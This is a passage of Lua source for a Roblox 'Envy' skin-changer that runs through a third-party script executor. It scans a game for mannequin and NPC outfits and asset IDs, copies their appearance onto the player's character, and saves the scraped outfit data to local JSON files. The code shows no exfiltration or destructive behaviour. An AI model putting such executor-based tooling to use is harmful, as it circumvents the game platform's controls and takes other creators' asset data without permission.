                        clone.Name = "Envy_" .. clone.Name
                        if clone:IsA("Accessory") then
                            local h = clone:FindFirstChild("Handle")
                            if h and h:IsA("BasePart") then
                                pcall(function()
                                    h.Anchored = false
                                    h.Massless = true
                                    h.CanCollide = false
                                    local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
                                    if root then h.CFrame = root.CFrame end
                                    h.AssemblyLinearVelocity = Vector3.zero
                                end)
                            end
                        end
                        if clone:IsA("Accessory") and hum then
                            hum:AddAccessory(clone)
                            task.spawn(ensureAccessoryWeld, clone, char)
                        else
                            clone.Parent = char
                        end
                        count = count + 1
                    end)
                end
            end
            return count
        end

        local function sanitizeChar(char)
            local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
            for _, d in ipairs(char:GetDescendants()) do
                if d:IsA("BasePart") then
                    pcall(function() d.Anchored = false end)
                    if root and d ~= root then
                        pcall(function()
                            pcall(function() d.Massless = true end)
                            if (d.Position - root.Position).Magnitude > 250 then
                                d.CFrame = root.CFrame
                                d.AssemblyLinearVelocity = Vector3.zero
                            end
                        end)
                    end
                elseif d:IsA("WeldConstraint") or d:IsA("Weld") or d:IsA("Motor6D") then
                    local p0 = d.Part0 or (d:IsA("WeldConstraint") and d.Part0)
                    local p1 = d.Part1
                    if (p0 and not p0:IsDescendantOf(char)) or (p1 and not p1:IsDescendantOf(char)) then
                        pcall(function() d:Destroy() end)
                    end
                end
            end
        end

        local function holdPosition(char, seconds)
            local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
            if not root or not root:IsA("BasePart") then return function() end end
            return function() end
        end

        local function applyLocalAppearance(outfit, char)
            local model, err = resolveSourceModel(outfit)
            if typeof(model) ~= "Instance" then
                return false, 0, err or "no mannequin data for this outfit"
            end

            local release = holdPosition(char, 6)

            clearAppearance(char)
            for _, p in ipairs(char:GetDescendants()) do
                if p:IsA("Weld") or p:IsA("ManualWeld") or p:IsA("Snap") or p:IsA("Motor6D") then
                    local p0, p1 = p.Part0, p.Part1
                    if p0 and p1 then
                        if not (p0:IsDescendantOf(char) and p1:IsDescendantOf(char)) then
                            p:Destroy()
                        end
                    end
                end
            end

            applyScales(char, outfit.body)
            task.wait()
            task.wait()

            local applied = 0
            for _, name in ipairs(RIG_LIMBS) do
                local source = model:FindFirstChild(name)
                local target = char:FindFirstChild(name)
                if copyPartLook(source, target) then applied = applied + 1 end
            end

            syncJoints(model, char)
            applied = applied + cloneWearables(model, char)

            for _, source in ipairs(model:GetDescendants()) do
                if isAppearanceObject(source) and source.Parent ~= model then
                    local nestedInAccessory = source:FindFirstAncestorOfClass("Accessory")
                    if not nestedInAccessory then
                        pcall(function()
                            local clone = source:Clone()
                            clone.Name = "Envy_" .. clone.Name
                            if clone:IsA("Accessory") then
                                local h = clone:FindFirstChild("Handle")
                                if h and h:IsA("BasePart") then
                                    h.Anchored = false
                                    h.Massless = true
                                    h.CanCollide = false
                                    local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
                                    if root then
                                        pcall(function()
                                            h.CFrame = root.CFrame
                                            h.AssemblyLinearVelocity = Vector3.zero
                                        end)
                                    end
                                    for _, w in ipairs(h:GetChildren()) do
                                        if w:IsA("Weld") or w:IsA("WeldConstraint") or w:IsA("Motor6D") then w:Destroy() end
                                    end
                                end
                            end
                            if clone:IsA("Accessory") and getHum(char) then
                                getHum(char):AddAccessory(clone)
                            else
                                clone.Parent = char
                            end
                            applied = applied + 1
                        end)
                    end
                end
            end

            sanitizeChar(char)

            task.wait()
            for _, name in ipairs(RIG_LIMBS) do
                local source = model:FindFirstChild(name)
                local target = char:FindFirstChild(name)
                if source and target and source:IsA("BasePart") and target:IsA("BasePart") then
                    pcall(function() target.Size = source.Size end)
                    copyAttachments(source, target)
                end
            end
            syncJoints(model, char)
            sanitizeChar(char)
            task.wait()
            release()

            local hrp = char:FindFirstChild("HumanoidRootPart")
            if hrp then
                task.wait(0.1)
                hrp.CFrame = hrp.CFrame * CFrame.new(0, 2, 0)
            end
            return true, applied
        end

        local function wearOutfit(outfit)
            local char = getChar()
            if not char or not getHum(char) then return false, 0, 1, "character unavailable" end
            backupOriginal(char)

            local ok, applied, err = applyLocalAppearance(outfit, char)
            if not ok then return false, 0, 1, err end
            CurrentOutfit = outfit
            
            for _, p in ipairs(char:GetDescendants()) do
                if p:IsA("BasePart") then
                    pcall(function()
                        p.Anchored = false
                        p.AssemblyLinearVelocity = Vector3.zero
                    end)
                end
            end
            
            local hrp = char:FindFirstChild("HumanoidRootPart")
            if hrp then
                task.wait(0.1)
                hrp.CFrame = hrp.CFrame * CFrame.new(0, 2, 0)
            end
            return true, applied, 0, nil
        end

        restoreOutfit = function()
            local char = getChar()
            if not char then return false, "no character" end
            if not OriginalAppearance then return true end

            local release = holdPosition(char, 4)
            for _, p in ipairs(char:GetDescendants()) do
                if p:IsA("BasePart") then p.Anchored = false end
            end

            clearAppearance(char)

            local hum = getHum(char)
            if hum then
                for name, number in pairs(OriginalAppearance.scales) do
                    local value = hum:FindFirstChild(name)
                    if value and value:IsA("NumberValue") then pcall(function() value.Value = number end) end
                end
            end
            task.wait()
            for _, object in ipairs(OriginalAppearance.objects) do
                pcall(function()
                    local clone = object:Clone()
                    if clone:IsA("Accessory") and hum then hum:AddAccessory(clone) else clone.Parent = char end
                end)
            end
            for name, info in pairs(OriginalAppearance.limbs) do
                copyPartLook(info.source, char:FindFirstChild(name))
                local target = char:FindFirstChild(name)
                if target then
                    pcall(function() target.Size = info.size end)
                    pcall(function() target.Color = info.color end)
                    pcall(function() target.Transparency = info.transparency end)
                    pcall(function() target.Material = info.material end)
                end
            end
            for _, d in ipairs(char:GetDescendants()) do
                if d:IsA("Motor6D") and d.Part0 and d.Part1 then
                    local j = OriginalAppearance.joints and OriginalAppearance.joints[d.Part0.Name .. "|" .. d.Part1.Name]
                    if j then pcall(function() d.C0 = j.C0; d.C1 = j.C1 end) end
                end
            end
            sanitizeChar(char)
            release()
            CurrentOutfit = nil
            return true
        end

        -- Persistence after respawn
        local Reapplying = false
        local function reapplyAfterRespawn(char)
            if not CurrentOutfit or Reapplying then return end
            Reapplying = true
            task.spawn(function()
                pcall(function()
                    char:WaitForChild("Humanoid", 10)
                    char:WaitForChild("HumanoidRootPart", 10)
                end)
                task.wait(0.8)
                local outfit = CurrentOutfit
                if outfit and char and char.Parent then
                    OriginalAppearance = nil
                    backupOriginal(char)
                    pcall(applyLocalAppearance, outfit, char)
                end
                Reapplying = false
            end)
        end

        if _G.__EnvyRespawnConn then
            pcall(function() _G.__EnvyRespawnConn:Disconnect() end)
        end
        _G.__EnvyRespawnConn = LP.CharacterAdded:Connect(reapplyAfterRespawn)

        -- ============================================================
        -- SCAN LOGIC
        -- ============================================================
        local MANNEQUIN_WORDS = { "mannequin", "dummy", "display", "npc", "model", "stand", "preview", "avatar", "rig" }

        local function looksLikeMannequin(model)
            if not model or not model:IsA("Model") then return false end
            if isRealPlayerCharacter(model) then return false end
            local wearables, limbs = 0, 0
            for _, d in ipairs(model:GetDescendants()) do
                if d:IsA("Accessory") or d:IsA("Hat") or d:IsA("Shirt") or d:IsA("Pants")
                    or d:IsA("ShirtGraphic") or d:IsA("CharacterMesh") or d:IsA("BodyColors") then
                    wearables = wearables + 1
                elseif d:IsA("BasePart") then
                    for _, n in ipairs(RIG_LIMBS) do
                        if d.Name == n then limbs = limbs + 1 break end
                    end
                end
            end
            if wearables > 0 and limbs >= 3 then return true end
            local low = model.Name:lower()
            for _, w in ipairs(MANNEQUIN_WORDS) do
                if low:find(w) and limbs >= 4 then return true end
            end
            return false
        end

        local function scan(onProgress)
            Results = {}
            Seen = {}
            Outfits = {}
            local seenModels = {}
            local seenSigs = {}
            local scanned = 0
            local limitHit = false

            local function limitReached()
                return OutfitLimit > 0 and #Outfits >= OutfitLimit
            end

            local function record(id, source, path)
                if id and not Seen[id] then
                    Seen[id] = true
                    table.insert(Results, { id = id, source = source, path = path })
                end
            end

            local function deepScan(model)
                if not model then return end
                for _, d in ipairs(model:GetDescendants()) do
                    for _, prop in ipairs(DEEP_ID_PROPS) do
                        pcall(function()
                            local v = d[prop]
                            local s
                            if type(v) == "number" and v > 0 then
                                s = "rbxassetid://" .. tostring(v)
                            elseif type(v) == "string" and v ~= "" then
                                s = v
                            end
                            if s then
                                local id = s:match("(%d+)")
                                record(id, d.ClassName .. "." .. prop .. " (Deep)", d:GetFullName())
                            end
                        end)
                    end
                end
                local hum = model:FindFirstChildOfClass("Humanoid")
                if hum then
                    pcall(function()
                        local desc = hum:GetAppliedDescription()
                        if not desc then return end
                        for _, f in ipairs(DESC_NUM_FIELDS) do
                            pcall(function()
                                local v = desc[f]
                                if type(v) == "number" and v > 0 then
                                    record(tostring(v), "HumanoidDescription." .. f, model:GetFullName())
                                end
                            end)
                        end
                        for _, f in ipairs(DESC_STR_FIELDS) do
                            pcall(function()
                                local v = desc[f]
                                if type(v) == "string" then
                                    for id in v:gmatch("%d+") do
                                        record(id, "HumanoidDescription." .. f, model:GetFullName())
                                    end
                                end
                            end)
                        end
                        pcall(function()
                            for _, a in ipairs(desc:GetAccessories(true)) do
                                record(tostring(a.AssetId), "Description.Accessory." ..
                                    tostring(a.AccessoryType):gsub("^Enum%.AccessoryType%.", ""), model:GetFullName())
                            end
                        end)
                    end)
                end
            end

            local function captureModel(model)
                if not model or seenModels[model] or isRealPlayerCharacter(model) then return end
                seenModels[model] = true
                local okO, items, body = pcall(readOutfit, model)
                pcall(deepScan, model)
                if not (okO and items and (#items > 0 or body)) then return end
                local sig = outfitSignature(items, body)
                if seenSigs[sig] then return end
                seenSigs[sig] = true

                local descSnap
                pcall(function()
                    local hum = model:FindFirstChildOfClass("Humanoid")
                    local appliedDesc = hum and hum:GetAppliedDescription()
                    if appliedDesc then descSnap = appliedDesc:Clone() end
                end)
                local mannequin
                pcall(function() mannequin = serializeModel(model) end)
                local entry = {
                    name = model.Name,
                    path = model:GetFullName(),
                    items = items,
                    body = body,
                    model = model,
                    data = mannequin,
                    desc = descSnap,
                    sig = sig,
                }
                table.insert(Outfits, entry)
                if not OutfitSigs[sig] then
                    OutfitSigs[sig] = true
                    EntryBySig[sig] = entry
                    table.insert(SavedOutfits, entry)
                else
                    local existing = EntryBySig[sig]
                    if existing and mannequin and type(mannequin.parts) == "table" and next(mannequin.parts) then
                        existing.data = mannequin
                        existing.body = body or existing.body
                        existing.items = items or existing.items
                        existing.model = model
                    end
                end
            end

            for _, rootName in ipairs(SCAN_ROOTS) do
                local ok, root = pcall(function() return game:GetService(rootName) end)
                if not ok or not root then
                    root = game:FindFirstChild(rootName)
                end
                if root then
                    local ok2, descendants = pcall(function() return root:GetDescendants() end)
                    if ok2 then
                        for _, inst in ipairs(descendants) do
                            if limitReached() then limitHit = true break end
                            scanned = scanned + 1

                            if inst:IsA("Humanoid") then
                                captureModel(inst.Parent)
                            elseif inst:IsA("Model") and not seenModels[inst]
                                and not inst:FindFirstChildOfClass("Humanoid") then
                                if looksLikeMannequin(inst) then captureModel(inst) end
                            end

                            if limitReached() then limitHit = true break end

                            if not isPlayerOwned(inst) then
                                for _, prop in ipairs(ASSET_PROPS) do
                                    local okp, val = pcall(function() return inst[prop] end)
                                    if okp then
                                        local id = extractId(val)
                                        record(id, inst.ClassName .. "." .. prop, inst:GetFullName())
                                    end
                                end
                            end
                            if scanned % 2000 == 0 then
                                if onProgress then onProgress(scanned, #Results) end
                                task.wait()
                            end
                        end
                    end
                end
                if limitHit then break end
            end

            table.sort(Results, function(a, b) return tonumber(a.id) < tonumber(b.id) end)
            table.sort(Outfits, function(a, b) return a.name < b.name end)
            table.sort(SavedOutfits, function(a, b) return a.name < b.name end)
            if onProgress then onProgress(scanned, #Results) end
            return Results
        end

        -- ============================================================
        -- UI HELPERS
        -- ============================================================
        local function corner(parent, r)
            local c = Instance.new("UICorner")
            c.CornerRadius = UDim.new(0, r or 6)
            c.Parent = parent
            return c
        end
        local function stroke(parent, col, th)
            local s = Instance.new("UIStroke")
            s.Color = col or BORDER
            s.Thickness = th or 1
            s.Parent = parent
            return s
        end
        local function label(parent, text, size, col, bold)
            local t = Instance.new("TextLabel")
            t.BackgroundTransparency = 1
            t.Font = bold and Enum.Font.GothamBold or Enum.Font.Gotham
            t.Text = text
            t.TextSize = size or 13
            t.TextColor3 = col or WHITE
            t.TextXAlignment = Enum.TextXAlignment.Left
            t.Parent = parent
            return t
        end

        -- ============================================================
        -- UI BUILDING
        -- ============================================================
        local scMain = Instance.new("Frame", parent)
        scMain.Size = UDim2.new(1,0,1,0)
        scMain.BackgroundColor3 = BG
        scMain.BorderSizePixel = 0
        scMain.Active = true
        scMain.Draggable = false
        corner(scMain, 0)

        -- header
        local header = Instance.new("Frame", scMain)
        header.Size = UDim2.new(1, 0, 0, 40)
        header.BackgroundTransparency = 1

        local title = label(header, "ENVY  •  SKIN CHANGER", 14, WHITE, true)
        title.Position = UDim2.fromOffset(6, 0)
        title.Size = UDim2.new(1, -60, 1, 0)

        local divider = Instance.new("Frame", scMain)
        divider.Size = UDim2.new(1, -12, 0, 1)
        divider.Position = UDim2.fromOffset(6, 40)
        divider.BackgroundColor3 = BORDER
        divider.BorderSizePixel = 0

        -- tabs
        local tabBar = Instance.new("Frame", scMain)
        tabBar.Size = UDim2.new(1, -12, 0, 30)
        tabBar.Position = UDim2.fromOffset(6, 44)
        tabBar.BackgroundTransparency = 1

        local tabLayout = Instance.new("UIListLayout", tabBar)
        tabLayout.FillDirection = Enum.FillDirection.Horizontal
        tabLayout.Padding = UDim.new(0, 4)

        local pages = {}
        local tabButtons = {}
        local currentTab = "SCAN"

        local function makeTab(name)
            local b = Instance.new("TextButton")
            b.Size = UDim2.fromOffset(72, 28)
            b.BackgroundColor3 = CARD_BG
            b.Text = name
            b.TextColor3 = DIM
            b.Font = Enum.Font.GothamBold
            b.TextSize = 11
            b.AutoButtonColor = false
            b.Parent = tabBar
            corner(b, 4)
            local st = stroke(b, BORDER)
            tabButtons[name] = { btn = b, stroke = st }
            return b
        end

        local function makePage()
            local p = Instance.new("Frame", scMain)
            p.Size = UDim2.new(1, -12, 1, -90)
            p.Position = UDim2.fromOffset(6, 80)
            p.BackgroundTransparency = 1
            p.Visible = false
            return p
        end

        local renderFavourites
        local function setTab(name)
            currentTab = name
            if name == "FAVOURITES" and renderFavourites then pcall(renderFavourites) end
            for n, t in pairs(tabButtons) do
                local active = (n == name)
                t.btn.BackgroundColor3 = active and CARD_HOV or CARD_BG
                t.btn.TextColor3 = active and WHITE or DIM
                t.stroke.Color = active and BORDER2 or BORDER
            end
            for n, p in pairs(pages) do
                p.Visible = (n == name)
            end
        end

        makeTab("SCAN").MouseButton1Click:Connect(function() setTab("SCAN") end)
        local onOutfitsTab
        makeTab("OUTFITS").MouseButton1Click:Connect(function()
            setTab("OUTFITS")
            if onOutfitsTab then task.spawn(onOutfitsTab) end
        end)
        makeTab("FAVOURITES").MouseButton1Click:Connect(function() setTab("FAVOURITES") end)

        pages["SCAN"] = makePage()
        pages["OUTFITS"] = makePage()
        pages["FAVOURITES"] = makePage()
        pages["RESULTS"] = makePage()

        -- // SCAN PAGE
        local status = { Text = "" }
        local info = { Text = "" }
        local scanBtn = Instance.new("TextButton", pages["SCAN"])
        scanBtn.Size = UDim2.new(1, 0, 0, 36)
        scanBtn.BackgroundColor3 = CARD_BG
        scanBtn.Text = "SCAN"
        scanBtn.TextColor3 = WHITE
        scanBtn.Font = Enum.Font.GothamBold
        scanBtn.TextSize = 14
        scanBtn.AutoButtonColor = false
        corner(scanBtn, 6)
        local scanStroke = stroke(scanBtn, BORDER2)

        scanBtn.MouseEnter:Connect(function() scanBtn.BackgroundColor3 = CARD_HOV end)
        scanBtn.MouseLeave:Connect(function() scanBtn.BackgroundColor3 = CARD_BG end)

        -- Outfit Limit
        local limitLabel = label(pages["SCAN"], "Scan outfits -", 11, DIM, true)
        limitLabel.Position = UDim2.fromOffset(2, 44)
        limitLabel.Size = UDim2.new(0, 100, 0, 24)

        local limitBox = Instance.new("TextBox", pages["SCAN"])
        limitBox.Size = UDim2.new(1, -110, 0, 24)
        limitBox.Position = UDim2.fromOffset(108, 44)
        limitBox.BackgroundColor3 = CARD_BG
        limitBox.Text = ""
        limitBox.PlaceholderText = "0 = all outfits"
        limitBox.PlaceholderColor3 = DIM
        limitBox.TextColor3 = WHITE
        limitBox.Font = Enum.Font.GothamBold
        limitBox.TextSize = 11
        limitBox.ClearTextOnFocus = false
        corner(limitBox, 4)
        stroke(limitBox, BORDER)

        limitBox:GetPropertyChangedSignal("Text"):Connect(function()
            local clean = limitBox.Text:gsub("%D", "")
            if clean ~= limitBox.Text then limitBox.Text = clean return end
            OutfitLimit = tonumber(clean) or 0
        end)

        -- // RESULTS PAGE
        local listFrame = Instance.new("ScrollingFrame", pages["RESULTS"])
        listFrame.Size = UDim2.new(1, 0, 1, -34)
        listFrame.BackgroundColor3 = CARD_BG
        listFrame.BorderSizePixel = 0
        listFrame.ScrollBarThickness = 3
        listFrame.ScrollBarImageColor3 = BORDER2
        listFrame.CanvasSize = UDim2.new()
        listFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
        corner(listFrame, 6)
        stroke(listFrame, BORDER)

        local pad = Instance.new("UIPadding", listFrame)
        pad.PaddingTop = UDim.new(0, 4)
        pad.PaddingLeft = UDim.new(0, 4)
        pad.PaddingRight = UDim.new(0, 4)
        pad.PaddingBottom = UDim.new(0, 4)

        local listLayout = Instance.new("UIListLayout", listFrame)
        listLayout.Padding = UDim.new(0, 3)
        listLayout.SortOrder = Enum.SortOrder.LayoutOrder

        local copyBtn = Instance.new("TextButton", pages["RESULTS"])
        copyBtn.Size = UDim2.new(0.5, -3, 0, 24)
        copyBtn.Position = UDim2.new(0, 0, 1, -24)
        copyBtn.BackgroundColor3 = CARD_BG
        copyBtn.Text = "COPY ALL IDS"
        copyBtn.TextColor3 = DIM
        copyBtn.Font = Enum.Font.GothamBold
        copyBtn.TextSize = 10
        copyBtn.AutoButtonColor = false
        corner(copyBtn, 4)
        stroke(copyBtn, BORDER)

        local saveBtn = Instance.new("TextButton", pages["RESULTS"])
        saveBtn.Size = UDim2.new(0.5, -3, 0, 24)
        saveBtn.Position = UDim2.new(0.5, 3, 1, -24)
        saveBtn.BackgroundColor3 = CARD_BG
        saveBtn.Text = "SAVE TO FILE"
        saveBtn.TextColor3 = DIM
        saveBtn.Font = Enum.Font.GothamBold
        saveBtn.TextSize = 10
        saveBtn.AutoButtonColor = false
        corner(saveBtn, 4)
        stroke(saveBtn, BORDER)

        -- // SAVING
        local SAVE_FOLDER = "EnvyAssetScanner"
        local OUTFIT_DIR  = SAVE_FOLDER .. "/outfits"
        local LIB_PATH    = SAVE_FOLDER .. "/outfit_library.json"
        local INDEX_PATH  = OUTFIT_DIR .. "/index.json"
        local LastSaveReport = { files = 0, withData = 0, noData = 0, failed = 0 }

        local function ensureFolders()
            if not makefolder then return end
            pcall(function()
                if not (isfolder and isfolder(SAVE_FOLDER)) then makefolder(SAVE_FOLDER) end
                if not (isfolder and isfolder(OUTFIT_DIR)) then makefolder(OUTFIT_DIR) end
            end)
        end

        local function sanitize(v, depth)
            depth = depth or 0
            if depth > 24 then return nil end
            local t = typeof(v)
            if t == "number" then
                if v ~= v or v == math.huge or v == -math.huge then return 0 end
                return v
            elseif t == "string" or t == "boolean" then
                return v
            elseif t == "EnumItem" then
                return tostring(v):gsub("^Enum%.[%w_]+%.", "")
            elseif t == "Color3" then
                return { v.R, v.G, v.B }
            elseif t == "Vector3" then
                return { v.X, v.Y, v.Z }
            elseif t == "CFrame" then
                return { v:GetComponents() }
            elseif t == "table" then
                local out = {}
                local isArray = #v > 0
                for k, val in pairs(v) do
                    local kt = type(k)
                    if kt == "string" or kt == "number" then
                        local sv = sanitize(val, depth + 1)
                        if sv ~= nil then
                            if isArray and kt == "number" then out[#out + 1] = sv
                            else out[tostring(k)] = sv end
                        end
                    end
                end
                return out
            end
            return nil
        end

        local function safeEncode(tbl)
            local ok, res = pcall(function() return HttpService:JSONEncode(tbl) end)
            if ok and type(res) == "string" then return res end
            return nil, tostring(res)
        end

        local function sigKey(sig, name)
            local h = 5381
            for i = 1, #sig do
                h = (h * 33 + sig:byte(i)) % 4294967296
            end
            local clean = tostring(name or "outfit"):gsub("[^%w_%-]", "_"):sub(1, 40)
            return clean .. "_" .. string.format("%08x", h)
        end

        local function plainOutfit(o)
            local body
            if o.body then
                body = {}
                for k, v in pairs(o.body) do
                    if k ~= "snap" and k ~= "geom" then body[k] = v end
                end
            end
            return sanitize({
                name = o.name,
                path = o.path,
                sig = o.sig or outfitSignature(o.items, o.body),
                items = o.items,
                body = body,
                fromPlace = o.fromPlace or game.PlaceId,
                savedAt = os.time(),
                data = o.data,
            })
        end

        local function ensureData(o)
            if hasRigData(o.data) then return true end
            local m = rawget(o, "model")
            if typeof(m) == "Instance" and m:IsDescendantOf(game) then
                local ok, data = pcall(serializeModel, m)
                if ok and data then o.data = data return true end
            end
            return o.data ~= nil
        end

        local function saveOutfitFiles(list)
            ensureFolders()
            local report = { files = 0, withData = 0, noData = 0, failed = 0 }
            local index, written = {}, {}
            for _, o in ipairs(list) do
                local sig = o.sig or outfitSignature(o.items, o.body)
                o.sig = sig
                if not written[sig] then
                    written[sig] = true
                    pcall(ensureData, o)
                    local plain = plainOutfit(o)
                    local key = sigKey(sig, o.name)
                    local path = OUTFIT_DIR .. "/" .. key .. ".json"
                    local json, err = safeEncode(plain)
                    if json then
                        local okW = pcall(writefile, path, json)
                        if okW then
                            report.files = report.files + 1
                            if hasRigData(plain.data) then report.withData = report.withData + 1
                            else report.noData = report.noData + 1 end
                            table.insert(index, { sig = sig, file = key .. ".json", name = o.name,
                                fromPlace = plain.fromPlace, hasData = hasRigData(plain.data) })
                        else
                            report.failed = report.failed + 1
                        end
                    else
                        report.failed = report.failed + 1
                    end
                end
            end
            local merged, bySig = {}, {}
            for _, e in ipairs(index) do
                if not bySig[e.sig] then bySig[e.sig] = true; table.insert(merged, e) end
            end
            if isfile and readfile and isfile(INDEX_PATH) then
                pcall(function()
                    local old = HttpService:JSONDecode(readfile(INDEX_PATH))
                    for _, e in ipairs((old and old.outfits) or {}) do
                        if e.sig and not bySig[e.sig] then
                            bySig[e.sig] = true
                            table.insert(merged, e)
                        end
                    end
                end)
            end
            local idxJson = safeEncode({ savedAt = os.time(), outfits = merged })
            if idxJson then pcall(writefile, INDEX_PATH, idxJson) end
            LastSaveReport = report
            return report
        end

        local function saveResults()
            if #Results == 0 and #Outfits == 0 and #SavedOutfits == 0 then return false, "nothing to save" end
            if not writefile then return false, "executor has no writefile" end

            ensureFolders()

            local toSave, seenSig = {}, {}
            for _, src in ipairs({ SavedOutfits, Outfits }) do
                for _, o in ipairs(src) do
                    local sig = o.sig or outfitSignature(o.items, o.body)
                    o.sig = sig
                    if not seenSig[sig] then seenSig[sig] = true; table.insert(toSave, o) end
                end
            end

            local report = saveOutfitFiles(toSave)

            pcall(function()
                local library, bySig = {}, {}
                if isfile and isfile(LIB_PATH) and readfile then
                    pcall(function()
                        local old = HttpService:JSONDecode(readfile(LIB_PATH))
                        for _, o in ipairs((old and old.outfits) or {}) do
                            if o.sig and not bySig[o.sig] then bySig[o.sig] = true; table.insert(library, o) end
                        end
                    end)
                end
                for _, o in ipairs(toSave) do
                    local p = plainOutfit(o)
                    if p.sig and not bySig[p.sig] then bySig[p.sig] = true; table.insert(library, p) end
                end
                local lj = safeEncode({ savedAt = os.time(), outfits = library })
                if lj then writefile(LIB_PATH, lj) end
            end)

            if report.files > 0 then
                return true, ("%s (%d outfits, %d with full data, %d failed)")
                    :format(OUTFIT_DIR, report.files, report.withData, report.failed)
            end
            return false, "write failed"
        end

        -- ============================================================
        -- LIBRARY LOADING
        -- ============================================================
        local LibraryLoaded = false

        local function registerSaved(o)
            if type(o) ~= "table" then return false end
            local sig = o.sig or outfitSignature(o.items or {}, o.body)
            if OutfitSigs[sig] then
                local existing = EntryBySig[sig]
                if existing and not hasRigData(existing.data) and hasRigData(o.data) then
                    existing.data = o.data
                    existing.body = existing.body or o.body
                    existing.items = (existing.items and #existing.items > 0) and existing.items or (o.items or {})
                end
                return false
            end
            OutfitSigs[sig] = true
            local entry = {
                name = o.name or "Saved outfit",
                path = o.path or "saved library",
                items = o.items or {},
                body = o.body,
                data = o.data,
                sig = sig,
                fromPlace = o.fromPlace,
                saved = true,
            }
            EntryBySig[sig] = entry
            table.insert(SavedOutfits, entry)
            table.insert(Outfits, entry)
            return true
        end

        local function loadLibrary()
            if not (readfile and isfile) then return false, 0 end
            local added, missingData = 0, 0

            local function loadFile(path)
                if not isfile(path) then return end
                local ok, decoded = pcall(function() return HttpService:JSONDecode(readfile(path)) end)
                if not ok or type(decoded) ~= "table" then return end
                if decoded.outfits then
                    for _, o in ipairs(decoded.outfits) do
                        if registerSaved(o) then
                            added = added + 1
                            if not hasRigData(o.data) then missingData = missingData + 1 end
                        end
                    end
                else
                    if registerSaved(decoded) then
                        added = added + 1
                        if not hasRigData(decoded.data) then missingData = missingData + 1 end
                    end
                end
            end

            if isfile(INDEX_PATH) then
                local ok, idx = pcall(function() return HttpService:JSONDecode(readfile(INDEX_PATH)) end)
                if ok and type(idx) == "table" then
                    for _, e in ipairs(idx.outfits or {}) do
                        if e.file then pcall(loadFile, OUTFIT_DIR .. "/" .. e.file) end
                    end
                end
            end
            if listfiles and isfolder and isfolder(OUTFIT_DIR) then
                pcall(function()
                    for _, path in ipairs(listfiles(OUTFIT_DIR)) do
                        if path:sub(-5) == ".json" and not path:find("index%.json$") then
                            pcall(loadFile, path)
                        end
                    end
                end)
            end
            pcall(loadFile, LIB_PATH)

            table.sort(Outfits, function(a, b) return tostring(a.name) < tostring(b.name) end)
            table.sort(SavedOutfits, function(a, b) return tostring(a.name) < tostring(b.name) end)
            LibraryLoaded = true
            if missingData > 0 then
                warn(("[ENVY LOAD] %d saved outfits have no mannequin data (re-scan the game they came from)"):format(missingData))
            end
            return true, added
        end

        -- ============================================================
        -- OUTFITS PAGE
        -- ============================================================
        local outfitFrame = Instance.new("ScrollingFrame", pages["OUTFITS"])
        outfitFrame.Size = UDim2.new(1, 0, 1, -34)
        outfitFrame.BackgroundColor3 = CARD_BG
        outfitFrame.BorderSizePixel = 0
        outfitFrame.ScrollBarThickness = 3
        outfitFrame.ScrollBarImageColor3 = BORDER2
        outfitFrame.CanvasSize = UDim2.new()
        outfitFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
        corner(outfitFrame, 6)
        stroke(outfitFrame, BORDER)

        local opad = Instance.new("UIPadding", outfitFrame)
        opad.PaddingTop = UDim.new(0, 4)
        opad.PaddingLeft = UDim.new(0, 4)
        opad.PaddingRight = UDim.new(0, 4)
        opad.PaddingBottom = UDim.new(0, 4)

        local olayout = Instance.new("UIGridLayout", outfitFrame)
        olayout.CellSize = UDim2.new(0.333, -6, 0, 132)
        olayout.CellPadding = UDim2.new(0, 4, 0, 4)
        olayout.SortOrder = Enum.SortOrder.LayoutOrder

        -- ============================================================
        -- FAVOURITES PAGE
        -- ============================================================
        local favFrame = Instance.new("ScrollingFrame", pages["FAVOURITES"])
        favFrame.Size = UDim2.new(1, 0, 1, 0)
        favFrame.BackgroundColor3 = CARD_BG
        favFrame.BorderSizePixel = 0
        favFrame.ScrollBarThickness = 3
        favFrame.ScrollBarImageColor3 = BORDER2
        favFrame.CanvasSize = UDim2.new()
        favFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
        corner(favFrame, 6)
        stroke(favFrame, BORDER)

        local fpad = Instance.new("UIPadding", favFrame)
        fpad.PaddingTop = UDim.new(0, 4)
        fpad.PaddingLeft = UDim.new(0, 4)
        fpad.PaddingRight = UDim.new(0, 4)
        fpad.PaddingBottom = UDim.new(0, 4)

        local flayout = Instance.new("UIGridLayout", favFrame)
        flayout.CellSize = UDim2.new(0.333, -6, 0, 132)
        flayout.CellPadding = UDim2.new(0, 4, 0, 4)
        flayout.SortOrder = Enum.SortOrder.LayoutOrder

        local favEmpty = label(pages["FAVOURITES"], "No favourites yet — tap ☆ on an outfit in the OUTFITS tab.", 12, DIM)
        favEmpty.Position = UDim2.fromOffset(6, 6)
        favEmpty.Size = UDim2.new(1, -12, 0, 20)
        favEmpty.ZIndex = 3
        favEmpty.Visible = false

        local outfitSaveBtn = Instance.new("TextButton", pages["OUTFITS"])
        outfitSaveBtn.Size = UDim2.new(0.40, -3, 0, 24)
        outfitSaveBtn.Position = UDim2.new(0, 0, 1, -24)
        outfitSaveBtn.BackgroundColor3 = CARD_BG
        outfitSaveBtn.Text = "SAVE OUTFITS TO FILE"
        outfitSaveBtn.TextColor3 = DIM
        outfitSaveBtn.Font = Enum.Font.GothamBold
        outfitSaveBtn.TextSize = 10
        outfitSaveBtn.AutoButtonColor = false
        corner(outfitSaveBtn, 4)
        stroke(outfitSaveBtn, BORDER)

        local restoreBtn = Instance.new("TextButton", pages["OUTFITS"])
        restoreBtn.Size = UDim2.new(0.34, -3, 0, 24)
        restoreBtn.Position = UDim2.new(0.40, 3, 1, -24)
        restoreBtn.BackgroundColor3 = CARD_BG
        restoreBtn.Text = "RESTORE MY OUTFIT"
        restoreBtn.TextColor3 = DIM
        restoreBtn.Font = Enum.Font.GothamBold
        restoreBtn.TextSize = 10
        restoreBtn.AutoButtonColor = false
        corner(restoreBtn, 4)
        stroke(restoreBtn, BORDER)

        local clearBtn = Instance.new("TextButton", pages["OUTFITS"])
        clearBtn.Size = UDim2.new(0.26, 0, 0, 24)
        clearBtn.Position = UDim2.new(0.74, 3, 1, -24)
        clearBtn.BackgroundColor3 = CARD_BG
